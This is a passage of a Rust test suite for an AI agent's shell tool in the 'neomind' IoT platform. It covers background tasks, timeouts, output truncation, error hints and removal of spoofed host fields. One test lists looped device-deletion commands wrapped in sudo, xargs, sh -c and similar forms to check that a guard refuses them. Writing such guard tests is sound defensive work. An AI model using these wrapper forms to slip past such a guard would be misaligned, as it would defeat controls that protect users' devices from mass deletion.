        let out_str = waited.data["stdout"].as_str().unwrap_or("");
        assert!(
            out_str.contains("STEP_2"),
            "expected STEP_2 after handoff, got {out_str:?}"
        );

        // Legacy ShellTool fallback also remains functional.
        let legacy_status = tool
            .execute(serde_json::json!({
                "task_id": task_id,
                "task_action": "status"
            }))
            .await
            .expect("legacy shell fallback should succeed");
        assert_eq!(legacy_status.data["task_id"], "t1");

        let after_schema = tool.parameters();
        assert_eq!(after_schema["properties"].as_object().unwrap().len(), 5);
        assert!(after_schema["properties"].get("task_id").is_none());
        assert_eq!(after_schema["required"], serde_json::json!(["command"]));
    }

    #[test]
    fn decode_utf8_streaming_handles_split_chinese_and_invalid_bytes() {
        let sample = "你好，世界！后台日志输出。".as_bytes();
        let mut carry = Vec::new();
        let mut out = String::new();
        // Feed 2 bytes at a time so 3-byte Chinese characters split across chunks.
        for chunk in sample.chunks(2) {
            super::exec::decode_utf8_streaming(&mut carry, chunk, &mut out);
        }
        super::exec::flush_utf8_carry(&mut carry, &mut out);
        assert_eq!(out, "你好，世界！后台日志输出。");
        assert!(!out.contains('\u{FFFD}'));

        // Genuine invalid UTF-8 byte produces one replacement char without corrupting neighbors.
        let mut bad_carry = Vec::new();
        let mut bad_out = String::new();
        super::exec::decode_utf8_streaming(&mut bad_carry, &[b'a', 0xFF], &mut bad_out);
        super::exec::decode_utf8_streaming(&mut bad_carry, "中".as_bytes(), &mut bad_out);
        super::exec::flush_utf8_carry(&mut bad_carry, &mut bad_out);
        assert_eq!(bad_out, "a\u{FFFD}中");
    }

    #[tokio::test]
    async fn zero_timeout_rejected_and_explicit_timeout_caps_background_ttl() {
        let tool = ShellTool::new(ShellConfig {
            enabled: true,
            timeout_secs: 10,
            max_output_chars: 10000,
        });
        let err_num = tool
            .execute(serde_json::json!({ "command": "echo hi", "timeout": 0 }))
            .await
            .unwrap_err();
        assert!(matches!(err_num, ToolError::InvalidArguments(_)));

        let err_str = tool
            .execute(serde_json::json!({ "command": "echo hi", "timeout": "0" }))
            .await
            .unwrap_err();
        assert!(matches!(err_str, ToolError::InvalidArguments(_)));

        #[cfg(unix)]
        {
            let tm = std::sync::Arc::new(tasks::SessionTaskManager::with_timeouts(
                std::time::Duration::from_millis(80),
                std::time::Duration::from_secs(30),
            ));
            let base = ShellTool::new(ShellConfig {
                enabled: true,
                timeout_secs: 5,
                max_output_chars: 10000,
            });
            base.set_task_manager(std::sync::Arc::clone(&tm));
            let bg_tool = base.for_chat_session("sess-explicit-ttl");

            let handoff = bg_tool
                .execute(serde_json::json!({
                    "command": "sleep 10",
                    "timeout": 1
                }))
                .await
                .expect("explicit 1s > 80ms hands off to background");
            let task_id = handoff.data["task_id"].as_str().unwrap().to_string();

            // Wait slightly past explicit 1s deadline — task must already be timed_out
            // rather than waiting for tm.max_ttl() (30s).
            let waited = bg_tool
                .execute(serde_json::json!({
                    "task_id": task_id,
                    "task_action": "wait",
                    "wait_seconds": 3
                }))
                .await
                .expect("wait completes near explicit 1s timeout");
            assert_eq!(waited.data["status"], "timed_out");
            tm.stop_all_for_session("sess-explicit-ttl").await;
        }
    }

    #[tokio::test]
    async fn execute_task_action_returns_structured_lost_status_for_missing_task() {
        let tm = std::sync::Arc::new(tasks::SessionTaskManager::with_timeouts(
            std::time::Duration::from_millis(200),
            std::time::Duration::from_secs(10),
        ));
        let base = ShellTool::new(ShellConfig {
            enabled: true,
            timeout_secs: 5,
            max_output_chars: 10000,
        });
        base.set_task_manager(std::sync::Arc::clone(&tm));
        let tool = base.for_chat_session("sess-lost");

        let out = tool
            .execute(serde_json::json!({
                "task_id": "t99",
                "task_action": "wait"
            }))
            .await
            .expect("missing task should return structured lost status");
        assert!(out.success);
        assert_eq!(out.data["task_id"], "t99");
        assert_eq!(out.data["status"], "lost");
        assert!(
            out.data["note"]
                .as_str()
                .unwrap_or("")
                .contains("restarted")
        );
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn explicit_timeout_above_max_ttl_is_not_clipped_to_default_max_ttl() {
        let tm = std::sync::Arc::new(tasks::SessionTaskManager::with_timeouts(
            std::time::Duration::from_millis(50),
            std::time::Duration::from_millis(200),
        ));
        let base = ShellTool::new(ShellConfig {
            enabled: true,
            timeout_secs: 5,
            max_output_chars: 10000,
        });
        base.set_task_manager(std::sync::Arc::clone(&tm));
        let tool = base.for_chat_session("sess-long-explicit");

        let handoff = tool
            .execute(serde_json::json!({
                "command": "sleep 0.5 && echo SURVIVED_200MS",
                "timeout": 2
            }))
            .await
            .expect("hands off to background");
        let task_id = handoff.data["task_id"].as_str().unwrap().to_string();

        let waited = tool
            .execute(serde_json::json!({
                "task_id": task_id,
                "task_action": "wait",
                "wait_seconds": 3
            }))
            .await
            .expect(
                "explicit 2s timeout must let 500ms command finish despite 200ms default max_ttl",
            );
        assert_eq!(waited.data["status"], "completed");
        assert!(
            waited.data["stdout"]
                .as_str()
                .unwrap_or("")
                .contains("SURVIVED_200MS")
        );
        tm.stop_all_for_session("sess-long-explicit").await;
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn task_command_misuse_is_intercepted_and_json_handoff_note_emitted() {
        let tm = std::sync::Arc::new(tasks::SessionTaskManager::with_timeouts(
            std::time::Duration::from_millis(200),
            std::time::Duration::from_secs(10),
        ));
        let base = ShellTool::new(ShellConfig {
            enabled: true,
            timeout_secs: 10,
            max_output_chars: 10000,
        });
        base.set_task_manager(std::sync::Arc::clone(&tm));
        let tool = base.for_chat_session("sess-misuse");

        let cap = classify_shell_capability_with_args("task_id", &serde_json::json!({}));
        assert!(cap.read_only);

        let handoff = tool
            .execute(serde_json::json!({
                "command": "sh -c 'sleep 0.8; echo MISUSE_OK'",
                "timeout": 5
            }))
            .await
            .expect("soft handoff should succeed");
        assert_eq!(handoff.data["task_id"], "t1");
        let note = handoff.data["note"].as_str().unwrap_or("");
        assert!(note.contains("Do NOT re-run"));
        assert!(note.contains("call `task`"));
        assert!(note.contains("\"task_id\": \"t1\""));

        let err = tool
            .execute(serde_json::json!({ "command": "task_id" }))
            .await
            .unwrap_err();
        match err {
            ToolError::InvalidArguments(msg) => {
                assert!(msg.contains("Active background tasks: t1"));
                assert!(msg.contains("dedicated `task` tool"));
                assert!(msg.contains("\"task_id\": \"t1\""));
            }
            other => panic!("expected InvalidArguments, got {other:?}"),
        }
        let err_action = tool
            .execute(serde_json::json!({ "command": "task_action" }))
            .await
            .unwrap_err();
        assert!(matches!(err_action, ToolError::InvalidArguments(_)));

        for form in [
            "t1",
            "status t1",
            "task_id=t1",
            "shell(task_id=\"t1\", task_action=\"status\")",
        ] {
            let res = tool
                .execute(serde_json::json!({ "command": form }))
                .await
                .unwrap_or_else(|e| panic!("form {form:?} should dispatch cleanly: {e:?}"));
            assert_eq!(res.data["task_id"], "t1");
        }

        let dup = tool
            .execute(serde_json::json!({
                "command": "sh -c 'sleep 0.8; echo MISUSE_OK'",
                "timeout": 5
            }))
            .await
            .expect("duplicate running command should short-circuit");
        assert_eq!(dup.data["already_running"], true);
        assert_eq!(dup.data["task_id"], "t1");
        assert_eq!(tm.list_running("sess-misuse").len(), 1);

        let normal = tool
            .execute(serde_json::json!({ "command": "echo t1" }))
            .await
            .expect("echo t1 runs normally");
        assert_eq!(normal.data["exit_code"], 0);
        assert!(normal.data["stdout"].as_str().unwrap_or("").contains("t1"));

        let unknown_tid = tool
            .execute(serde_json::json!({ "command": "t99" }))
            .await
            .expect("unknown t99 falls through to shell");
        assert_ne!(unknown_tid.data["exit_code"], 0);

        let waited = tool
            .execute(serde_json::json!({ "command": "wait t1", "wait_seconds": 5 }))
            .await
            .expect("wait t1 dispatches cleanly");
        assert_eq!(waited.data["status"], "completed");
        assert!(
            waited.data["stdout"]
                .as_str()
                .unwrap_or("")
                .contains("MISUSE_OK")
        );

        tm.stop_all_for_session("sess-misuse").await;
    }

    #[test]
    fn spill_truncated_output_skips_small_and_writes_oversized() {
        let (small_out, small_err, small_path) =
            super::subprocess::spill_truncated_output("hello", "", 100);
        assert_eq!(small_out, "hello");
        assert_eq!(small_err, "");
        assert!(small_path.is_none());

        let mut big = String::new();
        for i in 1..=300 {
            if i == 150 {
                big.push_str("NEEDLE_IN_THE_MIDDLE_4921\n");
            } else {
                big.push_str(&format!(
                    "line {i:04} filler payload for truncation check\n"
                ));
            }
        }
        let (trunc_out, _trunc_err, spill_path) =
            super::subprocess::spill_truncated_output(&big, "", 600);
        let path = spill_path.expect("oversized output must write spill file");
        assert!(path.is_file());
        let saved = std::fs::read_to_string(&path).unwrap();
        assert!(saved.contains("NEEDLE_IN_THE_MIDDLE_4921"));
        assert!(trunc_out.contains("full output"));
        assert!(trunc_out.contains(&path.display().to_string()));
        let _ = std::fs::remove_file(path);
    }

    #[tokio::test]
    async fn shell_tool_exposes_full_output_path_when_truncated() {
        let tool = ShellTool::new(ShellConfig {
            enabled: true,
            timeout_secs: 10,
            max_output_chars: 600,
        });
        let res = tool
            .execute(serde_json::json!({
                "command": "python3 -c \"for i in range(1, 201): print('MID_NEEDLE_77' if i == 100 else f'row={i:03d} telemetry nominal payload')\""
            }))
            .await
            .expect("oversized shell output succeeds");
        assert_eq!(res.data["exit_code"], 0);
        let full_path = res.data["full_output_path"]
            .as_str()
            .expect("full_output_path present when stdout exceeds max_output_chars");
        let saved = std::fs::read_to_string(full_path).unwrap();
        assert!(saved.contains("MID_NEEDLE_77"));
        assert!(
            res.data["stdout"]
                .as_str()
                .unwrap_or("")
                .contains(full_path)
        );
        let _ = std::fs::remove_file(full_path);
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn foreground_large_output_with_bg_handoff_enabled_preserves_middle_needle_in_spill_file()
    {
        if !std::process::Command::new("python3")
            .arg("--version")
            .output()
            .is_ok_and(|o| o.status.success())
        {
            return;
        }
        let tool = ShellTool::new(ShellConfig {
            enabled: true,
            timeout_secs: 60,
            max_output_chars: 10_000,
        });
        let tm = std::sync::Arc::new(tasks::SessionTaskManager::with_timeouts(
            Duration::from_secs(20),
            Duration::from_secs(120),
        ));
        tool.set_task_manager(tm);
        let bound = tool.for_chat_session("s-spill-1200");

        let res = bound
            .execute(serde_json::json!({
                "command": "python3 -c \"for i in range(1, 1201): print('2026-12-15T12:00:00Z ERROR inverter CRITICAL_FAULT code=E-4921' if i == 600 else f'2026-12-15T12:00:00Z INFO telemetry_collector seq={i:04d} bus_voltage=48.1V status=nominal')\""
            }))
            .await
            .expect("1200-line shell command succeeds");
        assert_eq!(res.data["exit_code"], 0);
        let full_path = res.data["full_output_path"]
            .as_str()
            .expect("full_output_path must be set");
        let saved = std::fs::read_to_string(full_path).unwrap();
        assert!(saved.contains("seq=0001"), "line 1 was evicted!");
        assert!(saved.contains("CRITICAL_FAULT"), "middle needle missing!");
        assert!(saved.contains("E-4921"), "middle error code missing!");
        assert!(saved.contains("seq=1200"), "line 1200 missing!");
        let _ = std::fs::remove_file(full_path);
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn exit_126_permission_denied_emits_interpreter_hint() {
        if !std::process::Command::new("python3")
            .arg("--version")
            .output()
            .is_ok_and(|o| o.status.success())
        {
            return;
        }
        let tmp = tempfile::tempdir().unwrap();
        let script = tmp.path().join("calc tool.py");
        std::fs::write(&script, "print(400)\n").unwrap();

        let tool = ShellTool::new(ShellConfig {
            enabled: true,
            timeout_secs: 10,
            max_output_chars: 10_000,
        });
        let cmd = format!("\"{}\"", script.display());
        let res = tool
            .execute(serde_json::json!({ "command": cmd }))
            .await
            .expect("exit 126 returns ToolOutput");
        assert_eq!(res.data["exit_code"], 126);
        let stderr = res.data["stderr"].as_str().unwrap_or("");
        assert!(
            stderr.contains("python3") && stderr.contains("126"),
            "expected python3 exit 126 interpreter hint, got: {stderr}"
        );
    }

    #[test]
    fn exit_126_hint_checks_actual_file_extension_not_substring() {
        let pyc_hint = subprocess::subprocess_non_executable_hint(
            "/tmp/.python/run.pyc",
            Some(126),
            "sh: /tmp/.python/run.pyc: Permission denied",
        )
        .expect("exit 126 produces hint");
        assert!(
            !pyc_hint.contains("`python3 \"<path>\"`"),
            ".python/run.pyc must get generic interpreter hint, got: {pyc_hint}"
        );
        assert!(pyc_hint.contains("chmod +x"));

        let quoted_py_hint = subprocess::subprocess_non_executable_hint(
            "\"/tmp/my dir/calc tool.py\" --tag x",
            Some(126),
            "sh: /tmp/my dir/calc tool.py: Permission denied",
        )
        .expect("exit 126 produces hint");
        assert!(
            quoted_py_hint.contains("python3"),
            "quoted .py target should get python3 hint, got: {quoted_py_hint}"
        );
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn detached_background_ampersand_child_does_not_hang_pipe_drain() {
        let tool = ShellTool::new(ShellConfig {
            enabled: true,
            timeout_secs: 10,
            max_output_chars: 10_000,
        });
        let started = std::time::Instant::now();
        let res = tool
            .execute(serde_json::json!({
                "command": "sh -c \"echo started; sleep 29 &\""
            }))
            .await
            .expect("ampersand child command should return promptly");
        let elapsed = started.elapsed();
        assert!(
            elapsed < std::time::Duration::from_secs(4),
            "detached & child caused pipe drain hang: {:?}",
            elapsed
        );
        assert_eq!(res.data["exit_code"], 0);
        let stdout = res.data["stdout"].as_str().unwrap_or("");
        let stderr = res.data["stderr"].as_str().unwrap_or("");
        assert!(stdout.contains("started"), "stdout={stdout:?}");
        assert!(
            stderr.contains("detached child") && stderr.contains("residual process group"),
            "expected detached child note in stderr, got: {stderr:?}"
        );
    }

    #[test]
    fn split_path_hint_catches_python_main_module_error_with_full_interpreter_path() {
        let cmd = "/usr/bin/python3 /Users/me/Library/Application Support/com.neomind.neomind/data/network_scan.py";
        let stderr = "/Applications/Xcode.app/Contents/Developer/usr/bin/python3: can't find '__main__' module in '/Users/me/Library/Application'";
        let hint = subprocess::subprocess_split_path_hint(cmd, stderr)
            .expect("must detect unquoted space-split path on python __main__ error");
        assert!(hint.contains("double quotes"), "got: {hint}");
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn stdin_null_prevents_interactive_command_hang_and_2_to_1_pipe_surfaces_split_hint() {
        let tool = ShellTool::new(ShellConfig {
            enabled: true,
            timeout_secs: 10,
            max_output_chars: 10_000,
        });

        // 1) Interactive stdin reader (`cat` with no file) must receive immediate EOF and exit 0 fast.
        let started = std::time::Instant::now();
        let cat_res = tool
            .execute(serde_json::json!({ "command": "cat" }))
            .await
            .expect("stdin=null cat must exit immediately");
        assert!(
            started.elapsed() < std::time::Duration::from_secs(2),
            "cat hung without Stdio::null: {:?}",
            started.elapsed()
        );
        assert_eq!(cat_res.data["exit_code"], 0);

        // 2) Pipeline with `2>&1 | head -n 5` masks exit code to 0; split-path error in stdout must still attach hint.
        if !std::process::Command::new("python3")
            .arg("--version")
            .output()
            .is_ok_and(|o| o.status.success())
        {
            return;
        }
        let tmp = tempfile::tempdir().unwrap();
        let spaced_dir = tmp.path().join("Application Support").join("neomind");
        std::fs::create_dir_all(&spaced_dir).unwrap();
        let script = spaced_dir.join("network_scan.py");
        std::fs::write(&script, "print('ok')\n").unwrap();

        let pipe_cmd = format!("python3 {} 2>&1 | head -n 5", script.display());
        let pipe_res = tool
            .execute(serde_json::json!({ "command": pipe_cmd }))
            .await
            .expect("piped command completes");
        assert_eq!(pipe_res.data["exit_code"], 0);
        let stdout = pipe_res.data["stdout"].as_str().unwrap_or("");
        assert!(
            stdout.contains("unquoted path with SPACES"),
            "expected split-path hint appended to stdout for 2>&1 | head pipe, got: {stdout:?}"
        );
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn wrapped_neomind_hint_is_omitted_on_failed_commands() {
        let tool = ShellTool::new(ShellConfig {
            enabled: true,
            timeout_secs: 10,
            max_output_chars: 10_000,
        });

        // Failing command mentioning `sh ` and `neomind ` must NOT append wrapped_neomind_hint to stdout.
        let fail_res = tool
            .execute(serde_json::json!({
                "command": "sh -c \"echo 'neomind device list'; exit 1\""
            }))
            .await
            .expect("command completes");
        assert_eq!(fail_res.data["exit_code"], 1);
        let fail_stdout = fail_res.data["stdout"].as_str().unwrap_or("");
        assert!(
            !fail_stdout.contains("You are calling `neomind` through a script wrapper"),
            "failed wrapped command must not pollute stdout with hint: {fail_stdout:?}"
        );

        // Succeeding wrapped command still emits the hint.
        let ok_res = tool
            .execute(serde_json::json!({
                "command": "sh -c \"echo 'neomind device list'\""
            }))
            .await
            .expect("command completes");
        assert_eq!(ok_res.data["exit_code"], 0);
        let ok_stdout = ok_res.data["stdout"].as_str().unwrap_or("");
        assert!(
            ok_stdout.contains("You are calling `neomind` through a script wrapper"),
            "successful wrapped command should still include hint: {ok_stdout:?}"
        );
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn non_piped_success_stdout_is_never_polluted_with_split_path_hint() {
        let tool = ShellTool::new(ShellConfig {
            enabled: true,
            timeout_secs: 10,
            max_output_chars: 10_000,
        });
        let res = tool
            .execute(serde_json::json!({
                "command": "printf '%s\\n' '/opt/demo/bin not found'; true /opt/demo/bin sub/arg"
            }))
            .await
            .expect("command completes");
        assert_eq!(res.data["exit_code"], 0);
        let stdout = res.data["stdout"].as_str().unwrap_or("");
        assert!(
            !stdout.contains("unquoted path with SPACES"),
            "non-piped exit 0 command must not have split-path hint appended to stdout: {stdout:?}"
        );
    }

    #[test]
    fn attach_chat_prepared_invoke_strips_spoofed_host_fields_and_classifies_args() {
        let mut spoofed = serde_json::json!({
            "command": "neomind device list",
            "_host_attach_error": "spoofed failure",
            "_host_prepared_operation_id": "spoofed-op-id",
            "_prepared_operation_id": "spoofed-legacy-id"
        });
        let cap = crate::agent::task_continuity::attach_chat_prepared_invoke("shell", &mut spoofed);
        assert!(cap.read_only, "device list should classify as read-only");
        assert!(
            spoofed
                .get(crate::agent::task_continuity::HOST_ATTACH_ERROR_ARG)
                .is_none(),
            "spoofed _host_attach_error must be stripped: {spoofed:?}"
        );
        assert!(
            spoofed
                .get(crate::agent::task_continuity::HOST_PREPARED_OPERATION_ARG)
                .is_none(),
            "spoofed _host_prepared_operation_id must be stripped: {spoofed:?}"
        );
        assert!(
            spoofed
                .get(crate::agent::task_continuity::PREPARED_OPERATION_ARG)
                .is_none(),
            "spoofed _prepared_operation_id must be stripped: {spoofed:?}"
        );

        let mut ext_cfg = serde_json::json!({
            "command": "neomind extension config weather-forecast-v2",
            "params": {"city": "Xiamen"}
        });
        let cfg_cap =
            crate::agent::task_continuity::attach_chat_prepared_invoke("shell", &mut ext_cfg);
        assert!(
            !cfg_cap.read_only,
            "extension config with structured params must classify as mutating"
        );

        let mut task_wait = serde_json::json!({
            "task_id": "t1"
        });
        let task_cap =
            crate::agent::task_continuity::attach_chat_prepared_invoke("shell", &mut task_wait);
        assert!(
            task_cap.read_only,
            "shell(task_id=...) with no command must classify as read-only"
        );
    }

    #[test]
    fn wrapped_or_piped_neomind_ignores_plain_mentions_and_quoted_operators() {
        assert!(super::exec::is_wrapped_or_piped_neomind(
            "sh -c \"echo 'neomind device list'\""
        ));
        assert!(super::exec::is_wrapped_or_piped_neomind(
            "python3 -c 'import subprocess; subprocess.run(\"neomind device list\")'"
        ));
        assert!(super::exec::is_wrapped_or_piped_neomind(
            "neomind device list | grep cam"
        ));
        assert!(!super::exec::is_wrapped_or_piped_neomind(
            "neomind rule create --condition \"a | b\""
        ));
        assert!(!super::exec::is_wrapped_or_piped_neomind(
            "echo \"neomind device list\""
        ));
        assert!(!super::exec::is_wrapped_or_piped_neomind(
            "cat a | grep \"neomind \""
        ));
    }

    #[test]
    fn wrapped_mutating_neomind_refusal_blocks_write_loops_and_same_target_batches() {
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                r#"for cmd in ping clear render_text; do neomind device control dev1 "$cmd"; done"#
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                r#"for id in d1 d2; do neomind device delete "$id"; done"#
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                r#"for id in d1 d2; do neomind device get "$id"; done"#
            )
            .is_none()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "neomind device control dev1 cmd1; neomind device control dev1 cmd2"
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "neomind device control dev1 stop && neomind device control dev2 stop"
            )
            .is_none()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                r#"neomind connector create --name c1 --adapter-type mqtt --config '{}' && neomind connector enable c1"#
            )
            .is_none()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal("sh -c \"echo 'neomind device list'\"")
                .is_none()
        );
        // Unquoted CJK command in shell chain/redirect helper must never panic on UTF-8 boundaries.
        assert!(super::exec::has_unquoted_shell_chain_or_redirect(
            "echo 你好世界 && echo ok"
        ));
        assert!(!super::exec::has_unquoted_shell_chain_or_redirect(
            "echo '你好世界 && echo ok'"
        ));
        assert!(!super::exec::has_unquoted_shell_chain_or_redirect(
            "echo \"你好世界2>/dev/null\""
        ));
        assert!(super::exec::has_unquoted_shell_chain_or_redirect(
            "echo 你好世界 2>/dev/null"
        ));

        // Masked command-not-found / traceback ignoring [Hint:] & Python chained-exception separator.
        assert!(crate::toolkit::tool::is_masked_command_not_found(
            "zsh:1: foo: command not found\n[Hint: split path]",
            ""
        ));
        assert!(crate::toolkit::tool::is_masked_command_not_found(
            "",
            "Traceback (most recent call last):\n  File \"a.py\", line 1\nKeyError: 'x'\n\nDuring handling of the above exception, another exception occurred:\n\nTraceback (most recent call last):\n  File \"b.py\", line 2\nRuntimeError: boom"
        ));

        // Non-refusal: `echo xargs` is not xargs in command position; post-loop `done && neomind ...` is outside the loop.
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "echo xargs && neomind device control dev1 ping"
            )
            .is_none()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "for id in d1 d2; do neomind device get \"$id\"; done && neomind rule enable r1"
            )
            .is_none()
        );

        // Bypasses that must be refused:
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "for id in d1 d2; do timeout 5s FOO=1 neomind device delete \"$id\"; done"
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "for id in d1 d2; do neomind dashboard snapshot \"$id\" --out /tmp/a.png; done"
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "for id in d1 d2; do neomind dashboard snapshot \"$id\" --share-url; done"
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "/usr/local/bin/neomind device control dev1 cmd1 2>/dev/null; /usr/local/bin/neomind device control dev1 cmd2"
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "neomind transform update t1 --enabled false --code 'return 1'; neomind transform update t1 --enabled true --code 'return 2'"
            )
            .is_some()
        );

        // Read-only loops with valid CLI flags must be ALLOWED:
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "for id in d1 d2; do neomind device get \"$id\" --metric values.battery; done"
            )
            .is_none()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "for id in d1 d2; do neomind device get \"$id\" --commands; done"
            )
            .is_none()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "for id in d1 d2; do neomind device history \"$id\" -t 24h --metric temp --compress=true; done"
            )
            .is_none()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "for st in online offline; do neomind device list --device-type sensor --status \"$st\" --summary; done"
            )
            .is_none()
        );

        // Mutating/variable loops and bypasses must be REFUSED:
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "for id in d1 d2; do neomind device $act \"$id\"; done"
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "for id in d1 d2; do sh -c \"neomind device delete $id\"; done"
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "echo d1 | xargs sh -ce 'neomind device delete \"$1\"' _"
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "if true; then for id in d1 d2; do neomind device delete \"$id\"; done; fi"
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "for i in 1; do for id in d1 d2; do neomind device delete \"$id\"; done; done"
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "for id in d1 d2; do sudo neomind device delete \"$id\"; done"
            )
            .is_some(),
            "sudo wrapper must not bypass mutating loop guard"
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "for id in d1 d2; do stdbuf -oL neomind device delete \"$id\"; done"
            )
            .is_some(),
            "stdbuf wrapper must not bypass mutating loop guard"
        );
        for wrapped_xargs in [
            "echo \"d1 d2\" | timeout 30 xargs -n1 neomind device delete",
            "echo \"d1 d2\" | sudo xargs -n1 neomind device delete",
            "echo \"d1 d2\" | env FOO=1 xargs -n1 neomind device delete",
            "echo \"d1 d2\" | nohup xargs -n1 neomind device delete",
        ] {
            assert!(
                super::exec::wrapped_mutating_neomind_refusal(wrapped_xargs).is_some(),
                "wrapped xargs must not bypass mutating loop guard: {wrapped_xargs}"
            );
        }
        assert!(
            super::argv_normalize::tokenize_neomind_command(r#"neomind device get "foo\\" | cat"#)
                .is_err(),
            "escaped backslash before closing quote must still expose trailing pipe"
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "for id in d1 d2; do neomind device delete \"$id\" & done"
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "for id in d1 d2; do x=$(neomind device delete \"$id\"); done"
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "for id in d1 d2; do \"neomind\" device delete \"$id\"; done"
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "for id in d1 d2; do nice -10 neomind device delete \"$id\"; done"
            )
            .is_some()
        );

        // Condition B edge cases (`FOO=neomind`, subshells, redirections, 3-level subcommands):
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "FOO=neomind neomind device control dev1 cmd1 >/tmp/a; (neomind device control dev1 cmd2)"
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "neomind device types delete t1; neomind device types delete t1"
            )
            .is_some()
        );

        // Second-pass loop-guard hardening regressions:
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "for id in d1 d2; do echo done; neomind device delete \"$id\"; done"
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "sh -c -- 'for id in d1 d2; do neomind device delete \"$id\"; done'"
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "sh +e -o errexit -c 'for id in d1 d2; do neomind device delete \"$id\"; done'"
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "echo $(for id in d1 d2; do neomind device delete \"$id\"; done)"
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "for id in d1 d2; do \"env\" FOO=1 \"neomind\" device delete \"$id\"; done"
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "echo d1 | \"xargs\" neomind device delete"
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "for id in d1 d2; do if neomind device delete \"$id\"; then echo ok; fi; done"
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "for id in d1 d2; do time neomind device delete \"$id\"; done"
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "for id in d1 d2; do neomind device get \"$id\" --format \"$FMT\"; done"
            )
            .is_none()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "for a in a b; do neomind extension config ext1 $a; done"
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "for a in a b; do neomind dashboard snapshot d1 $a; done"
            )
            .is_some()
        );
        assert!(
            super::exec::wrapped_mutating_neomind_refusal(
                "neomind device delete $a; neomind device delete $b"
            )
            .is_none()
        );
    }

    #[tokio::test]
    async fn cmd_alias_normalizes_to_command_without_overriding_explicit_command() {
        let mut aliased = serde_json::json!({ "cmd": "echo hi" });
        super::unwrap_nested_shell_json_args(&mut aliased);
        assert_eq!(aliased["command"], "echo hi");
        assert!(aliased.get("cmd").is_none());

        let mut explicit = serde_json::json!({
            "command": "echo keep",
            "cmd": "echo ignore"
        });
        super::unwrap_nested_shell_json_args(&mut explicit);
        assert_eq!(explicit["command"], "echo keep");

        let tool = ShellTool::new(ShellConfig {
            enabled: true,
            timeout_secs: 10,
            max_output_chars: 10_000,
        });
        let res = tool
            .execute(serde_json::json!({ "cmd": "echo alias_ok" }))
            .await
            .expect("cmd alias executes");
        assert_eq!(res.data["exit_code"], 0);
        assert!(
            res.data["stdout"]
                .as_str()
                .unwrap_or("")
                .contains("alias_ok")
        );
    }

    #[test]
    fn recovery_hint_guides_structured_params_on_shell_quote_syntax_errors() {
        let hint_device = ShellTool::recovery_hint(
            r#"neomind device control d1 render_text --params '{"text":"unterminated"#,
            "",
            "zsh:2: unmatched '\n",
        )
        .expect("quote error on neomind device control should yield hint");
        assert!(hint_device.starts_with("Shell quote syntax error"));
        assert!(hint_device.contains("params"));
        assert!(hint_device.contains("device control"));

        let hint_rule = ShellTool::recovery_hint(
            r#"neomind rule create --params '{"name":"r1"#,
            "",
            "bash: -c: line 1: unexpected EOF while looking for matching `''",
        )
        .expect("quote error on neomind rule create should yield hint");
        assert!(hint_rule.starts_with("Shell quote syntax error"));
        assert!(hint_rule.contains("rule create"));
    }

    #[tokio::test]
    async fn shell_result_bounds_oversized_command_echo_utf8_safely() {
